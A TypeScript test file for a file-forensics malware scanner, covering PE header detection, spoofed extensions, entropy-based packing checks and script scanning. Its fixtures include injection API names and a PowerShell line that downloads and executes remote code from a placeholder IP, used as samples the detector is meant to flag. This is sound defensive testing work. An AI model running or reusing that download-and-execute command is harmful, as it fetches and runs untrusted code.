import test from 'node:test';
import assert from 'node:assert/strict';
import {
  analyzeBinaryBufferSample,
  calculateShannonEntropy,
  detectMagicSignature,
} from './fileForensics';
import { formatBytes } from './threatEngine';

test('detects Windows PE (.exe) magic header and flags suspicious API indicators', () => {
  const payload = 'CreateRemoteThread VirtualAllocEx WriteProcessMemory http://198.51.100.42/drop.bin';
  const head = new Uint8Array(1024);
  head[0] = 0x4d; // M
  head[1] = 0x5a; // Z
  new TextEncoder().encodeInto(payload, head.subarray(64));

  const sig = detectMagicSignature(head, '.exe');
  assert.equal(sig.category, 'executable');
  assert.equal(sig.isExecutableBinary, true);

  const report = analyzeBinaryBufferSample({
    fileName: 'kurulum.exe',
    mimeType: 'application/x-msdownload',
    fileSizeBytes: 5_242_880,
    headBytes: head,
    sha256: 'a'.repeat(64),
    hashMode: 'full',
  });

  assert.equal(report.heuristicRiskLevel, 'malicious');
  assert.ok(report.heuristicRiskScore >= 60);
  assert.ok(report.suspiciousIndicators.length >= 3);
  assert.equal(report.extensionSpoofed, false);
});

test('flags spoofed .pdf extension disguising a Windows PE executable', () => {
  const head = new Uint8Array(256);
  head[0] = 0x4d;
  head[1] = 0x5a;

  const report = analyzeBinaryBufferSample({
    fileName: 'fatura_2026.pdf',
    mimeType: 'application/pdf',
    fileSizeBytes: 250_000,
    headBytes: head,
    sha256: 'b'.repeat(64),
    hashMode: 'full',
  });

  assert.equal(report.extensionSpoofed, true);
  assert.equal(report.heuristicRiskLevel, 'malicious');
  assert.ok(report.findings.some((f) => f.includes('uzantı sahteciliği')));
});

test('detects high-entropy packed executable and handles large 8.5 GB size metadata cleanly', () => {
  const head = new Uint8Array(4096);
  head[0] = 0x4d;
  head[1] = 0x5a;
  // Deterministic high-entropy byte sequence across 0..255
  for (let i = 2; i < head.length; i += 1) {
    head[i] = (i * 37 + 13) & 0xff;
  }

  const entropy = calculateShannonEntropy(head);
  assert.ok(entropy > 7.5);

  const sizeBytes = Math.round(8.5 * 1024 * 1024 * 1024);
  assert.equal(formatBytes(sizeBytes), '8.50 GB');

  const report = analyzeBinaryBufferSample({
    fileName: 'buyuk_setup.exe',
    mimeType: 'application/octet-stream',
    fileSizeBytes: sizeBytes,
    headBytes: head,
    sha256: 'c'.repeat(64),
    hashMode: 'sampled',
  });

  assert.equal(report.isPackedLikely, true);
  assert.equal(report.hashMode, 'sampled');
  assert.ok(report.heuristicRiskScore >= 50);
});

test('evaluates clean plain text or PNG file as safe', () => {
  const pngHead = new Uint8Array([0x89, 0x50, 0x4e, 0x47, 0x0d, 0x0a, 0x1a, 0x0a, 0, 0, 0, 0]);
  const sig = detectMagicSignature(pngHead, '.png');
  assert.equal(sig.category, 'media');

  const report = analyzeBinaryBufferSample({
    fileName: 'ekran_goruntusu.png',
    mimeType: 'image/png',
    fileSizeBytes: 120_000,
    headBytes: pngHead,
    sha256: 'd'.repeat(64),
    hashMode: 'full',
  });

  assert.equal(report.heuristicRiskLevel, 'safe');
  assert.equal(report.extensionSpoofed, false);
});

test('flags malicious PowerShell script preview', () => {
  const script =
    'powershell.exe -EncodedCommand UwB0AGEAcgB0AA== ; IEX (New-Object Net.WebClient).DownloadString("http://192.0.2.5/x")';
  const head = new TextEncoder().encode(script);

  const report = analyzeBinaryBufferSample({
    fileName: 'guncelleme.ps1',
    mimeType: 'text/plain',
    fileSizeBytes: head.length,
    headBytes: head,
    sha256: 'e'.repeat(64),
    hashMode: 'full',
    textPreview: script,
  });

  assert.equal(report.heuristicRiskLevel, 'malicious');
  assert.equal(report.dangerousExtension, true);
});
